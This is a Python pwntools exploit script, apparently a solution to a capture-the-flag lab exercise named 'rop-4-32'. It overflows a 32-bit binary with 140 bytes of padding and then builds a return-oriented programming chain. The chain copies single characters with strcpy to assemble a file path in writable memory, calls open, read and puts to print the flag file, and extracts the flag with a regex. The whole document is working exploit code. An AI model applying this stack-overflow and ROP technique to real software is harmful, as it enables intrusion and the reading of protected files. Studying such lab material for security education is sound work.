from pwn import *
import re

elf = ELF('./rop-4-32')
io = elf.process()

# function addresses
strcpy_addr = elf.symbols['strcpy']
open_addr = elf.symbols['open']
read_addr = elf.symbols['read']
puts_addr = elf.symbols['puts']

data_addr = 0x0804a040 # RW address
pop3_ret = 0x08048739 # gadget

target = "/home/labs/unit5/rop-4-32/flag" # file path to actual flag

payload = b"A" * 140 # padding

# search for each byte to build target string
for i, char in enumerate(target):
    char_addr = next(elf.search(char.encode())) # searches for specific characters

    # strcpy(dest, src)
    payload += p32(strcpy_addr)
    payload += p32(pop3_ret)
    payload += p32(data_addr + i) # destination
    payload += p32(char_addr) # source
    payload += p32(0) # junk for 3rd pop

null_addr = next(elf.search(b'\x00')) # null byte to remove extra characters at the end

# strcpy(dest, src)
payload += p32(strcpy_addr)
payload += p32(pop3_ret)
payload += p32(data_addr + len(target)) # destination, after end of flag
payload += p32(null_addr) # source
payload += p32(0) # junk for 3rd pop

# open(addr, 0)
payload += p32(open_addr) # calls open()
payload += p32(pop3_ret)
payload += p32(data_addr) # path
payload += p32(0) # O_RDONLY
payload += p32(0) # junk for 3rd pop

# read(3, addr, 100)
payload += p32(read_addr) # calls read()
payload += p32(pop3_ret)
payload += p32(3) # file descriptor 3 since 0, 1, and 2 are already used
payload += p32(data_addr) # buffer to store flag
payload += p32(100) # num bytes to read

# puts(addr)
payload += p32(puts_addr) # calls puts()
payload += b"B" * 4 # exit address
payload += p32(data_addr) # buffer with the flag

io.sendline(payload)

sleep(0.5)
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
